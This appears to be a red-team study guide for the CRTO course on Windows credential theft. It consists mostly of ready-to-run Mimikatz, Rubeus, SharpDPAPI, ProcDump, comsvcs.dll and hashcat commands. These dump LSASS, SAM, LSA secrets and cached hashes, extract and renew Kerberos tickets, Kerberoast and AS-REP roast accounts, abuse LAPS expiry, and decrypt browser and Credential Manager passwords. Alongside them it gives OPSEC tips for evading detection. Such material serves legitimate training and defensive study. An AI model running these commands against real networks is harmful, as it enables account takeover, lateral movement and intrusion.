# Credential Theft


Credential theft is the process of extracting authentication material from compromised hosts. Legitimate credentials grant broader, less suspicious access than exploits — a valid NTLM hash or Kerberos ticket is indistinguishable from normal authentication. CRTO covers multiple extraction points: LSASS memory, the SAM database, LSA secrets, cached domain logons, DPAPI-protected stores, and Kerberos ticket caches. Each has a different privilege requirement and detection profile, and choosing the right one depends on the target's defenses and the type of material needed.


---


## Credential Theft vs Token Theft


These two concepts serve different purposes and work at different levels.

**Credential theft** extracts reusable authentication material — NTLM hashes, AES keys, plaintext passwords, Kerberos tickets. This material can be used offline, transferred between machines, and persists until the password changes or tickets expire. Tools like Mimikatz and Rubeus perform credential theft.

**Token theft** duplicates a Windows access token from a running process. Tokens are tied to the lifetime of the logon session they belong to — if the user logs off or the source process exits, the token becomes invalid. Token theft is faster and leaves a lighter forensic footprint, but produces ephemeral access.

In practice, red teams use both: token theft for quick lateral checks when a target user has a process running on the current machine, and credential theft when durable, portable access is needed.


---


## LSASS and Cobalt Strike's Mimikatz Integration


The Local Security Authority Subsystem Service (LSASS) is the central credential cache on Windows. Each Security Support Provider (SSP) within LSASS handles a different authentication protocol and caches different material.

| SSP | Protocol | What It Caches |
| --- | --- | --- |
| NTLM | NTLMv1/v2 | NTLM hashes |
| Kerberos | Kerberos v5 | TGTs, service tickets, encryption keys |
| Digest (WDigest) | HTTP/LDAP Digest | Plaintext passwords (if enabled) |
| Schannel | TLS/SSL | PKI certificate credentials |
| CredSSP | RDP/Terminal Services | SSO delegation credentials |

Cobalt Strike embeds Mimikatz directly into Beacon. The `mimikatz` command runs arbitrary Mimikatz modules. Prefix modifiers change the execution context:

| Prefix | Effect |
| --- | --- |
| `!` | Elevates to SYSTEM before running the module |
| `@` | Impersonates Beacon's current thread token (useful for DCSync from a non-DC machine) |
| (none) | Runs in the current context |

Since Cobalt Strike 4.8, Mimikatz commands can be chained with semicolons in a single call.


---


## Dumping NTLM Hashes


The `sekurlsa::logonpasswords` module extracts NTLM hashes for all users who have authenticated on the machine since the last reboot. Plaintext passwords via WDigest are disabled by default on Windows 10 and Server 2016+.

```
mimikatz !sekurlsa::logonpasswords
```

Beacon provides the `logonpasswords` alias, which is functionally identical:

```
logonpasswords
```

The output includes the domain, username, NTLM hash, and (rarely on modern systems) plaintext password for each logon session. Computer account hashes (ending in `$`) are also returned and can be useful for Silver Ticket attacks.


### Dumping Kerberos Encryption Keys


The `sekurlsa::ekeys` module extracts AES256, AES128, and RC4 (NTLM) keys for logged-on users. AES keys are preferable to NTLM hashes for authentication because AES is the default Kerberos encryption type — using RC4/NTLM stands out as a downgrade.

```
mimikatz !sekurlsa::ekeys
```

Mimikatz labels all keys as `des_cbc_md4` regardless of actual type. Identify by length:

| Length | Actual Key Type |
| --- | --- |
| 64 characters | AES256 |
| 32 characters | AES128 or RC4 (NTLM) |

AES keys are salted and significantly slower to crack than raw NTLM hashes — approximately 1375 kH/s for AES256 versus 140 GH/s for NTLM on a modern GPU.


### Built-in hashdump


Beacon's `hashdump` command is a wrapper around SAM extraction. It retrieves NTLM hashes for local accounts only (not domain accounts) and requires administrator privileges.

```
hashdump
```

This is equivalent to `lsadump::sam` but more convenient for quick local account extraction.


### OPSEC Considerations


Both `sekurlsa` modules open a read handle to the LSASS process. This is logged via:

- Windows event 4656 (handle requested)
- Sysmon event 10 (process accessed)

The `GrantedAccess` mask `0x1010` (PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ) is a well-known Mimikatz indicator. Security drivers using kernel callbacks (`ObRegisterCallbacks`) receive notifications on LSASS handle creation and can block or alert on these operations.

LSASS Protected Process Light (PPL) prevents non-protected processes from opening handles to LSASS entirely. On systems with PPL enabled, Mimikatz's `sekurlsa` modules will fail unless PPL is disabled or bypassed first.


---


## Security Account Manager (SAM)


The SAM database stores NTLM hashes for local accounts only. It lives across two registry hives: `HKLM\SAM` and `HKLM\SYSTEM`. If a common local administrator password is reused across machines, a single SAM dump enables lateral movement to every machine sharing that password.

```
mimikatz !lsadump::sam
```

The output includes the RID, username, and NTLM hash for each local account. The RID-500 account is the built-in Administrator — even if renamed, it retains this RID.


### OPSEC

- Opens handles to the SAM and SYSTEM registry hives, generating detectable events.
- The RID-500 account is often disabled by policy, but its hash may still be valid on other machines if password reuse exists.


---


## LSA Secrets


LSA Secrets is a protected storage mechanism used by the Local Security Authority. It stores service account passwords, the machine account password (`$MACHINE.ACC`), EFS encryption keys, and other sensitive data. The secrets are kept in `HKLM\Security\Policy\Secrets`, encrypted with a key derived from the SYSTEM hive.

```
mimikatz !lsadump::secrets
```

The machine account password is particularly valuable — it can be used to forge Silver Tickets for any service running on that machine, or to authenticate as the computer account for LDAP operations.


### OPSEC

- Opens handles to the SECURITY and SYSTEM registry hives.
- Requires SYSTEM privileges.


---


## Cached Domain Credentials


Windows caches domain logon credentials locally so users can authenticate when a domain controller is unreachable. The number of cached logons is controlled by `CachedLogonCount` in the registry (default: 10). These are stored as MS-Cache v2 (DCC2) hashes.

```
mimikatz !lsadump::cache
```

DCC2 hashes cannot be used for pass-the-hash — they must be cracked offline. The cracking speed is dramatically slower than NTLM because DCC2 applies PBKDF2 with a configurable iteration count (default 10240).

```bash
hashcat -a 0 -m 2100 dcc2.hash wordlist.txt -r rules/dive.rule
```

The Hashcat format is `$DCC2$<iterations>#<username>#<hash>`. On a modern GPU, expect approximately 1085 kH/s — orders of magnitude slower than NTLM's 140 GH/s.


### OPSEC

- Opens handles to the SECURITY registry hive.
- Requires SYSTEM privileges.
- Cached credentials are only useful if cracked — prioritize targets with likely weak passwords.


---


## LSASS Memory Dump Techniques


An alternative to running Mimikatz on-target is to dump LSASS memory to a file and exfiltrate it for offline analysis. This avoids loading Mimikatz into memory on the target but creates a large file (often hundreds of megabytes) that must be transferred.


### MiniDumpWriteDump


The `MiniDumpWriteDump` API in `dbghelp.dll` creates a minidump of a target process. Custom tools wrap this API to dump LSASS. The dump file can then be processed with Mimikatz offline.

```
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```


### comsvcs.dll


The `MiniDump` export in `comsvcs.dll` (a legitimate Windows DLL) can dump any process if you provide the PID and an output path. Running via `rundll32.exe` avoids custom tooling.

```powershell
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Temp\lsass.dmp full
```

This requires SeDebugPrivilege (available at high integrity).


### ProcDump


Sysinternals ProcDump is a signed Microsoft binary. It can create minidumps using the `-ma` flag. Because it is Microsoft-signed, it bypasses many application whitelisting policies.

```
procdump.exe -accepteula -ma lsass.exe C:\Temp\lsass.dmp
```

Many EDR products now flag ProcDump targeting LSASS specifically, even though the binary itself is trusted.


### Task Manager


On a machine with GUI access (e.g., via RDP), Task Manager can create a dump file of any process. Right-click LSASS in the Details tab and select "Create dump file." This is the lowest-tech option and produces no command-line artifacts, but it does create a file on disk.


### OPSEC

- All memory dump techniques produce a file on disk that must be exfiltrated and cleaned up.
- The dump file contains all credentials cached in LSASS — treat it with the same sensitivity as extracted hashes.
- Network transfer of multi-hundred-megabyte dump files is noisy and may trigger DLP controls.
- Prefer direct Mimikatz execution (in-memory, no file) when OPSEC permits, and dump-based techniques when on-target execution is too risky.


---


## Kerberos Ticket Extraction


With elevated access, Rubeus can extract Kerberos TGTs and service tickets from all logon sessions on a machine. This uses LSA APIs (`LsaCallAuthenticationPackage`) rather than reading LSASS memory directly, avoiding the handle-based detections that `sekurlsa` modules trigger.

| Rubeus Command | Purpose |
| --- | --- |
| `triage` | List all logon sessions and their cached tickets |
| `dump` | Extract tickets as base64-encoded kirbi blobs |
| `describe` | Display ticket metadata (validity, renewal window) |
| `renew` | Renew a TGT before it expires |

### Triaging Tickets

```
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe triage
```

This lists every logon session and the Kerberos tickets cached in each. Tickets with `krbtgt` as the service name are TGTs; all others are service tickets.

### Dumping a Specific TGT

```
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:0x<LUID> /service:krbtgt /nowrap
```

The `/nowrap` flag outputs the base64 ticket on a single line for easier copy-paste.

### Ticket Lifetimes

TGTs default to a 10-hour lifetime and can be renewed for up to 7 days from the original issue time. Service tickets have shorter lifetimes. Use `describe` to inspect:

```
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe describe /ticket:<BASE64_TICKET>
```

### Renewing TGTs

A TGT can be renewed as long as the current time is before the `RenewTill` timestamp:

```
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe renew /ticket:<BASE64_TICKET> /nowrap
```

### Kerberos BOFs

RalfHacker's Kerberos BOFs provide Beacon Object File alternatives to Rubeus. BOFs execute in Beacon's process without spawning a child process or loading .NET, reducing the detection surface.

```
krb_triage
krb_dump /user:<USERNAME> /service:krbtgt
```


### OPSEC

- Ticket extraction via LSA APIs does not open a handle to LSASS and is not caught by kernel callbacks targeting process access — significantly stealthier than `sekurlsa` modules.
- BOFs execute inline in Beacon's process, avoiding `execute-assembly`'s fork-and-run pattern.
- Tickets have limited lifetimes (hours to days). Hashes remain valid until the password changes — weigh persistence needs.
- Must be running at high integrity to access other users' logon sessions.


---


## Kerberoasting


Kerberoasting targets domain accounts that have Service Principal Names (SPNs) set. An attacker requests TGS tickets for those SPNs, then cracks the encrypted portion offline to recover the service account password. Only human-created service accounts with weak passwords are viable targets — machine accounts have 128-character random passwords that are computationally infeasible to crack.

### Enumeration Before Roasting

Always enumerate targets first to identify high-value accounts and avoid unnecessary noise:

```
execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe -s "(&(samAccountType=805306368)(servicePrincipalName=*)(!samAccountName=krbtgt)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))" --attributes cn,samaccountname,serviceprincipalname
```

### Targeted Roasting

Request a TGS for a single SPN:

```
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /spn:<SPN> /simple /nowrap
```

### Bulk Roasting

Request TGS tickets for all non-default SPNs (noisier):

```
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /format:hashcat /simple
```

### Cracking

RC4-encrypted TGS hashes crack with Hashcat mode 13100:

```bash
hashcat -a 0 -m 13100 tgs.hash wordlist.txt -r rules/dive.rule
```


### OPSEC

- Each TGS request generates event 4769. A single user requesting many tickets in a short window is suspicious.
- Rubeus requests RC4 encryption by default. Modern environments use AES, making RC4 requests anomalous. Defenders can alert on TGS-REQs specifying RC4 exclusively.
- Honeypot SPNs (accounts with SPNs but no backing service) are a common detection mechanism — any TGS request for them is a high-fidelity alert. Enumerate and triage before roasting blindly.


---


## AS-REP Roasting


AS-REP Roasting targets accounts with Kerberos preauthentication disabled. Without preauth, the KDC responds to AS-REQs without verifying the caller's identity, returning an AS-REP containing a blob encrypted with the target's key. This blob can be cracked offline.

```
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asreproast /format:hashcat /nowrap
```

Crack with Hashcat mode 18200:

```bash
hashcat -a 0 -m 18200 asrep.hash wordlist.txt -r rules/dive.rule
```

Use `/format:hashcat` — Rubeus defaults to John the Ripper format.


### OPSEC

- Each AS-REQ generates event 4768. Multiple requests from a single source in rapid succession should trigger investigation.
- Like Kerberoasting, RC4 encryption requests stand out in AES-default environments.
- Accounts with preauth disabled are relatively rare — this makes the attack targeted but also easy to audit.


---


## LAPS


The Local Administrator Password Solution (LAPS) manages unique, randomly generated passwords for local administrator accounts across domain-joined machines. Passwords are stored in the `ms-Mcs-AdmPwd` attribute on computer objects in AD, readable only by explicitly delegated principals (typically Domain Admins and designated management groups).

| Component | Purpose |
| --- | --- |
| `ms-Mcs-AdmPwd` | Stores the plaintext password (DACL-protected) |
| `ms-Mcs-AdmPwdExpirationTime` | Password expiry timestamp (readable by any domain user) |
| `AdmPwd.dll` | LAPS client installed on managed machines |
| GPO setting | Controls rotation interval (`PasswordAgeDays`) |


### Checking for LAPS

```powershell
ls C:\Program Files\LAPS\CSE
```

### Finding LAPS-Managed Computers

```powershell
powershell Get-DomainComputer | ? { $_."ms-Mcs-AdmPwdExpirationTime" -ne $null } | select dnsHostName
```

### Finding Who Can Read Passwords

```powershell
powershell Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ObjectAceType -eq "ms-Mcs-AdmPwd" -and $_.ActiveDirectoryRights -match "ReadProperty" } | select ObjectDn, SecurityIdentifier
```

### Reading the Password

If the current user (or an impersonated identity) has delegated read access:

```powershell
powershell Get-DomainComputer -Identity <COMPUTER> -Properties ms-Mcs-AdmPwd
```

### Using the Password

```
make_token .\LapsAdmin <PASSWORD>
```

### Password Expiration Abuse

If `PwdExpirationProtectionEnabled` is not configured (disabled by default), an attacker with write access to the expiration attribute can push the expiry far into the future, preventing automatic rotation:

```powershell
powershell Set-DomainObject -Identity <COMPUTER> -Set @{'ms-Mcs-AdmPwdExpirationTime' = '136257686710000000'} -Verbose
```

This must be run as SYSTEM on the target machine, since computer objects have delegated write access to their own expiration attribute.


### OPSEC

- Reading `ms-Mcs-AdmPwd` generates LDAP read events that defenders can audit.
- A modified expiration date is visible to administrators, and a manual password reset restores it immediately.
- If expiration protection is enabled, setting the date beyond the policy window triggers an immediate password rotation, alerting defenders.


---


## Browser and Credential Manager Credentials


Beyond LSASS, credentials are cached in other system stores that can be accessed without touching the LSASS process.


### Browser Saved Passwords

Chromium-based browsers encrypt saved passwords with DPAPI and store them in a local SQLite database:

| Browser | Database Path |
| --- | --- |
| Chrome | `%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data` |
| Edge | `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data` |

SharpChrome reads and decrypts these at medium integrity — no elevation or LSASS handle required:

```
execute-assembly C:\Tools\SharpDPAPI\SharpChrome\bin\Release\SharpChrome.exe logins
```


### Windows Credential Manager

Credential Manager stores credentials saved by applications like Remote Desktop (`mstsc`). Two vaults exist: Web Credentials and Windows Credentials. The blobs are DPAPI-encrypted with the user's master key.

Enumerate saved credentials:

```powershell
run vaultcmd /listcreds:"Windows Credentials" /all
```

Decrypt credential blobs using the DC's backup key:

```
execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe credentials /rpc
```

The `/rpc` flag uses the Microsoft BackupKey Remote Protocol — the DC decrypts the user's master key remotely. This avoids touching LSASS entirely.


### Scheduled Task Credentials

Scheduled tasks configured to run as a specific user store DPAPI-encrypted credential blobs under the SYSTEM profile. With SYSTEM access:

```powershell
ls C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials
```

Decrypt by first extracting the master key GUID, then dumping cached DPAPI master keys from LSASS, and finally decrypting the blob:

```
mimikatz dpapi::cred /in:C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\<BLOB>
mimikatz !sekurlsa::dpapi
mimikatz dpapi::cred /in:C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\<BLOB> /masterkey:<KEY>
```


### OPSEC

- Browser and Credential Manager extraction operates at medium integrity and does not touch LSASS — stealthier than `sekurlsa` modules.
- The `/rpc` method generates network traffic to the DC but is otherwise quiet.
- Scheduled task credential recovery requires SYSTEM and opens a LSASS handle for `sekurlsa::dpapi`.
